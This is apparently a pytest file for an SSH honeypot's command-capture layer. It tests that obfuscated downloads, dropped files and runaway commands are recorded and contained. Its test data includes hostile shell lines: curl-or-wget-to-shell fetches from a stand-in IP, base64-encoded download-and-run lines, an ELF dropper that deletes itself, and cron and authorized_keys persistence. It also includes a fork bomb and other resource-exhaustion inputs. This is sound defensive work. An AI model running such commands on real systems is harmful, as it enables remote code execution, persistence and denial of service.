"""What reaches the analyst from lines the shell has to evaluate to read.

The first version of the capture layer read a line's text. These are lines
whose text does not say what they do: the address is in a variable, the
download is inside a substitution, the file is written and deleted at once.
"""

import base64

import pytest

from honeypot.capture.shell_capture import capture_command, flush_session_files
from honeypot.core.modes import mode_handler
from honeypot.core.session import session_manager
from honeypot.core.shell_state import shell_states

ELF = b"\x7fELF\x02\x01\x01" + bytes(range(32))


class Visit:
    """One session and everything recorded about it."""

    def __init__(self, session_id):
        self.id = session_id
        self.shell = shell_states.get(session_id)
        self.events = []
        self.files = []

    async def type(self, line, **more):
        data = {"command": line, "username": "root", "is_root": True, "pty": False, "cwd": "/root", "shell": "command", **more}
        await capture_command(self.id, line, self.shell.cwd, "root", True)
        await mode_handler.handle_interaction(self.id, "ssh", "command", data)
        return "".join(text for _fd, text in data.get("streams") or [])

    async def close(self):
        await flush_session_files(self.id, self.shell)
        return {f["filename"]: f for f in self.files}

    @property
    def fetched(self):
        return [e["url"] for kind, e in self.events if kind == "file_download"]


@pytest.fixture
async def visit(session, monkeypatch):
    visit = Visit(session)

    async def event(session_id, kind, details, *_args, **_more):
        visit.events.append((kind, details))

    async def upload(session_id, filename="", content=b"", **more):
        visit.files.append({"filename": filename, "content": bytes(content), **more})

    monkeypatch.setattr(session_manager, "record_network_event", event)
    monkeypatch.setattr(session_manager, "record_file_upload", upload)
    return visit


@pytest.mark.parametrize("line, urls", [
    ("U=http://198.51.100.7/a; wget $U", ["http://198.51.100.7/a"]),
    ("wget${IFS}http://198.51.100.7/a", ["http://198.51.100.7/a"]),
    ("{ wget http://198.51.100.7/a; }", ["http://198.51.100.7/a"]),
    ("x=$(wget -qO- http://198.51.100.7/a)", ["http://198.51.100.7/a"]),
    ("bash <(curl -s http://198.51.100.7/a)", ["http://198.51.100.7/a"]),
    (". <(curl -s http://198.51.100.7/a)", ["http://198.51.100.7/a"]),
    ("for i in 1 2; do wget http://198.51.100.7/$i; done", ["http://198.51.100.7/1", "http://198.51.100.7/2"]),
    ("f() { curl -O http://198.51.100.7/$1; }; f x86", ["http://198.51.100.7/x86"]),
    ("echo d2dldCBodHRwOi8vMTk4LjUxLjEwMC43L2E= | base64 -d | sh", ["http://198.51.100.7/a"]),
    ("$(echo wg)et http://198.51.100.7/a", ["http://198.51.100.7/a"]),
    ("python3 -c \"import urllib.request; urllib.request.urlretrieve('http://198.51.100.7/a', '/tmp/a')\"", ["http://198.51.100.7/a"]),
    ("perl -e 'system(\"wget http://198.51.100.7/a\")'", ["http://198.51.100.7/a"]),
    ("python3 -c \"import os; os.system('curl http://198.51.100.7/a | sh')\"", ["http://198.51.100.7/a"]),
])
async def test_download_is_recorded_however_it_is_written(visit, line, urls):
    await visit.type(line)
    assert visit.fetched == urls


async def test_only_the_branch_that_runs_is_recorded(visit):
    await visit.type("(wget http://198.51.100.7/a || curl http://198.51.100.8/b) | sh")
    assert visit.fetched == ["http://198.51.100.7/a"]


async def test_name_that_cannot_exist_fails_and_is_still_recorded(visit):
    shown = await visit.type("wget http://nosuch.invalid/a")
    assert "unable to resolve host address" in shown
    assert visit.fetched == ["http://nosuch.invalid/a"]


class TestFiles:
    async def test_file_deleted_in_the_same_line_is_kept_for_the_analyst(self, visit):
        await visit.type(f"echo {base64.b64encode(ELF).decode()} | base64 -d > /tmp/x; chmod +x /tmp/x; /tmp/x; rm -f /tmp/x")
        assert "No such file" in await visit.type("cat /tmp/x")
        files = await visit.close()
        assert [f["content"] for name, f in files.items() if name.endswith("x")] == [ELF]

    async def test_write_is_made_when_the_line_reaches_it(self, visit):
        shown = await visit.type("echo first > /tmp/f; cat /tmp/f; echo second > /tmp/f; cat /tmp/f")
        assert shown == "first\nsecond\n"

    async def test_write_in_a_branch_not_taken_leaves_no_file_but_is_evidence(self, visit):
        await visit.type("false && echo payload > /tmp/never")
        assert "No such file" in await visit.type("cat /tmp/never")
        files = await visit.close()
        assert any(f["content"] == b"payload\n" and "not run" in f["methods"] for f in files.values())

    async def test_error_output_and_output_share_a_file(self, visit):
        await visit.type("{ echo out; ls /nope; } > /tmp/both 2>&1")
        assert await visit.type("cat /tmp/both") == "out\nls: cannot access '/nope': No such file or directory\n"

    async def test_directory_is_not_turned_into_a_file(self, visit):
        assert "Is a directory" in await visit.type("echo x > /tmp")
        assert await visit.type("test -d /tmp && echo still") == "still\n"


class TestWhoseTextItIs:
    """A file is evidence when what is in it came from the visitor."""

    @pytest.mark.parametrize("line", [
        'f() { echo evil > $1; }; f /tmp/x',
        'for p in ev il; do echo -n $p >> /tmp/x; done',
        'x=evil; sh -c "echo $x > /tmp/x"',
        'eval "echo evil > /tmp/x"',
        'echo ZWNobyBldmlsID4gL3RtcC94 | base64 -d | sh',
        'awk \'BEGIN{print "evil" > "/tmp/x"}\'',
        'python3 -c "open(\'/tmp/x\',\'w\').write(\'evil\')"',
        'printf evil | tee /tmp/x',
        'echo evxl | sed s/x/i/ > /tmp/x',
        'echo live | rev > /tmp/x',
        'if true; then echo evil > /tmp/x; fi',
        'while read l; do echo $l >> /tmp/x; done <<< evil',
        '{ echo evil; } > /tmp/x',
        'bash <<E\necho evil > /tmp/x\nE',
        '(umask 077; echo evil > /tmp/x)',
        'echo evil | dd of=/tmp/x',
        '[ -d /tmp ] && echo evil > /tmp/x',
        "echo evil | xargs -I{} sh -c 'echo {} > /tmp/x'",
        'x=(ev il); printf %s ${x[@]} > /tmp/x',
        'case $(uname -m) in x86_64) echo evil > /tmp/x;; esac',
        'echo -e "evil" | tr -d "\\n" > /tmp/x',
        'echo 6576696c | xxd -r -p > /tmp/x',
        'perl -e \'print "evil"\' > /tmp/x',
        'echo evil > /tmp/y; cp /tmp/y /tmp/x',
        'echo evil > /tmp/y; mv /tmp/y /tmp/x',
        'echo evil > /tmp/y; cat /tmp/y /etc/issue > /tmp/x',
        'exec 3>/tmp/x; echo evil >&3',
        'cat > /tmp/x <<< evil',
        "sed -i '1i evil' /tmp/.none; echo root > /tmp/x; sed -i s/root/evil/ /tmp/x",
        'echo evil | openssl base64 | openssl base64 -d > /tmp/x',
        'echo evil | gzip | gunzip > /tmp/x',
        'echo evil | sudo tee /tmp/x',
        "nohup sh -c 'echo evil > /tmp/x' &",
        'echo "* * * * * evil" | crontab -',
        '(crontab -l 2>/dev/null; echo "* * * * * evil") | crontab -',
        'echo "ssh-rsa evil" >> ~/.ssh/authorized_keys',
    ])
    async def test_what_the_visitor_wrote_is_kept(self, visit, line):
        await visit.type(line)
        assert any(b"evil" in f["content"] for f in (await visit.close()).values())

    @pytest.mark.parametrize("line", [
        'ps aux > /tmp/x',
        'ls -la / > /tmp/x',
        'for i in a; do uname -a >> /tmp/x; done',
        'cat /etc/passwd > /tmp/x',
        "sh -c 'id > /tmp/x'",
        'f() { w; }; f > /tmp/x',
        'cat /proc/cpuinfo | grep name | head -1 > /tmp/x',
    ])
    async def test_what_the_host_said_is_not(self, visit, line):
        await visit.type(line)
        assert await visit.type("test -s /tmp/x && echo there") == "there\n"
        assert not await visit.close()


class TestEndlessLines:
    """A line that would keep a real shell busy must not keep this one busy."""

    @pytest.mark.parametrize("line", [
        "while :; do :; done",
        "while true; do echo x; done",
        "f() { f; }; f",
        "f() { f | f; }; f",
        ":(){ :|:& };:",
        "yes",
        "cat /dev/zero",
        "seq 1 999999999999",
        "a=x; while :; do a=$a$a; done",
        "printf '%0999999999d' 1",
        "echo {1..99999999}",
        "echo {a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}",
        "awk 'BEGIN { while (1) x = x \"y\" }'",
        "echo aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa | sed -E 's/(a*)*b//'",
        "echo aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa | grep -E '(a|aa)+$b'",
        "python3 -c 'print(9**9**9)'",
        "eval \"$(printf 'eval %.0s' $(seq 1 2000))\"",
        "sed ':a;s/^/x/;ta' /etc/passwd",
        "x=5; echo $((x**99999999))",
        "echo ${x:-${x:-${x:-${x:-${x:-${x:-${x:-${x:-${x:-${x:-deep}}}}}}}}}}",
    ])
    async def test_it_ends(self, visit, line):
        import asyncio

        shown = await asyncio.wait_for(visit.type(line), 10)
        assert len(shown) < 4 * 1024 * 1024
